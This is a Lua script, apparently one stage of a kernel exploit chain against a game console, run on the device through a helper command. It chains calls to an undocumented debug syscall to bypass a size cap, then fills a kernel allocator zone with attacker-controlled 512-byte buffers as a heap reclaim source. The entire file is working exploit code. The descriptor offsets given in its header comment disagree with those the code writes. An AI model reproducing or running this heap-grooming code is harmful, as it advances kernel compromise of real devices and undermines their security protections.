-- Stage B foundation: confirm the cmd-0xA controlled-content kernel allocator works in the game process.
-- Chain (S2): mdbg(0xB) create ctx -> mdbg(9) -> mdbg(8) sets td+0x528 bit 0x100 (bypass cmd 0xA cap-62)
--   -> mdbg(0xA, desc60, res) type4 = malloc(len+1,M_ZERO)+copyin(ptr,buf,len), held until exit.
-- desc (60B): +0x00 handle, +0x08 id1(dedup), +0x10 content ptr, +0x18 len(<=0x10000), +0x1C type=4.
-- len=511 -> malloc(512) = 512 UMA zone = bt softc zone (in-zone reclaim target).
-- We can't read the kernel buffer back (no kernel read), so success = clean ret on mdbg(0xA).
-- NON-DESTRUCTIVE. Run: python3 send_lua.py 192.168.48.93 9026 cmd0xa_test.lua

syscall.resolve({ getpid = 20, mdbg = 601, cpuset_setaffinity = 488 })

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function wr_dword(p, v)
  memory.write_byte(p + 0, v % 256)
  memory.write_byte(p + 1, math.floor(v / 256) % 256)
  memory.write_byte(p + 2, math.floor(v / 65536) % 256)
  memory.write_byte(p + 3, math.floor(v / 16777216) % 256)
end

function main()
  print("[0xA] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  local mask = memory.alloc(16); memory.write_qword(mask, 0); memory.write_qword(mask + 8, 0)
  memory.write_byte(mask, 1)
  print("[0xA] pin core0 ret=" .. num(syscall.cpuset_setaffinity(3, 1, -1, 16, mask)))

  local r_b = num(syscall.mdbg(0xB, 0, 0))
  print("[0xA] mdbg(0xB create-ctx) ret=" .. r_b .. " err=" .. errstr())
  local r_9 = num(syscall.mdbg(9, 0, 0))
  print("[0xA] mdbg(9) ret=" .. r_9 .. " err=" .. errstr())
  local out40 = memory.alloc(40); for i = 0, 39 do memory.write_byte(out40 + i, 0) end
  local r_8 = num(syscall.mdbg(8, out40, 40))
  print("[0xA] mdbg(8 set-bit-0x100) ret=" .. r_8 .. " err=" .. errstr())

  -- controlled content buffer (512 bytes, marker 0x41)
  local content = memory.alloc(512)
  for i = 0, 511 do memory.write_byte(content + i, 0x41) end

  -- register two buffers (unique id1 each) to confirm repeatability (the reclaim needs many)
  for n = 1, 2 do
    local desc = memory.alloc(60); for i = 0, 59 do memory.write_byte(desc + i, 0) end
    memory.write_qword(desc + 0x00, 0xdead0000 + n)   -- v310 handle (stored in entry+8)
    wr_dword(desc + 0x08, 0x1000 + n)                 -- id1 (dedup, unique per reg)
    wr_dword(desc + 0x0c, 0x2000 + n)                 -- id2 (dedup)
    memory.write_qword(desc + 0x18, content)          -- v312 content ptr
    wr_dword(desc + 0x20, 511)                        -- len -> malloc(512)
    wr_dword(desc + 0x24, 4)                           -- type 4 (no namei)
    local res = memory.alloc(8); memory.write_qword(res, 0)
    local r_a = num(syscall.mdbg(0xA, desc, res))
    print(string.format("[0xA] mdbg(0xA reg #%d) ret=%d err=%s res=0x%x", n, r_a, errstr(), num(memory.read_qword(res))))
  end
  print("[0xA] done (ret 0 => controlled 512-zone kernel buffer allocated+copyin'd => reclaim source works)")
end
main()
